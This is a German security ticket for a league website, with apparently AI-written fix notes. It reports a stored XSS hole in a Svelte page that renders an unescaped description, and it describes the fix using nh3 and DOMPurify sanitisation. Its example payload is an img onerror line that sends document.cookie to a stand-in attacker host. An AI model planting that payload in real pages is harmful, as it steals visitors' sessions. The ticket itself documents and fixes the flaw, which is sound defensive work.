# TICKET-20260527-SEC001: XSS in öffentlicher Liga-Beschreibung

**Datum:** 2026-05-27
**Typ:** Security
**Priorität:** Hoch
**Status:** Done

## Beschreibung

Die Liga-Beschreibung wird auf der öffentlichen Liga-Detailseite direkt als HTML gerendert:

```svelte
<!-- frontend/src/routes/ligen/[liga_id]/+page.svelte:236 -->
<div class="rich-content">{@html liga.beschreibung}</div>
```

`{@html}` deaktiviert Sveltes automatisches Escaping. Da die Beschreibung über den WYSIWYG-Editor (TipTap) gespeichert wird und nur durch die Berechtigung `wettkampf.change_liga` geschützt ist, kann ein Ligaleiter beliebigen HTML/JavaScript-Code einschleusen, der dann bei **jedem anonymen Besucher** der Liga-Seite ausgeführt wird (Stored XSS).

## Beispiel-Payload
```html
<img src=x onerror="document.location='https://angreifer.de/steal?c='+document.cookie">
```

## Akzeptanzkriterien

- Die Beschreibung wird vor der Ausgabe mit `DOMPurify` (Frontend) oder `bleach` (Backend) bereinigt
- Script-Tags, Event-Handler (`onerror`, `onload`, etc.) und `javascript:`-URLs werden entfernt
- Legitime Formatierungen (fett, kursiv, Überschriften, Listen) bleiben erhalten

---
## Claude's Notizen / Ausführung

**Lösung:** Defense in Depth — Bereinigung auf beiden Ebenen.

**Backend (`backend/wettkampf/api.py`):**
- `nh3` (0.3.5) installiert — Rust-basierter HTML-Sanitizer, moderner Nachfolger von `bleach`
- `_sanitize_html()` Helper mit Allowlist: `{p, br, strong, em, h2, h3, ul, ol, li}`
- In `create_liga` und `update_liga` wird `beschreibung` vor dem Speichern bereinigt
- `nh3==0.3.5` zu `requirements.txt` hinzugefügt

**Frontend (`frontend/src/routes/ligen/[liga_id]/+page.svelte`):**
- `dompurify` + `@types/dompurify` installiert
- `{@html liga.beschreibung}` → `{@html DOMPurify.sanitize(liga.beschreibung)}`
- DOMPurify verwendet die sichere Standard-Allowlist (blockiert alle Event-Handler und `javascript:`-URLs)
- Sicher für client-side rendering (kein SSR auf dieser Seite)
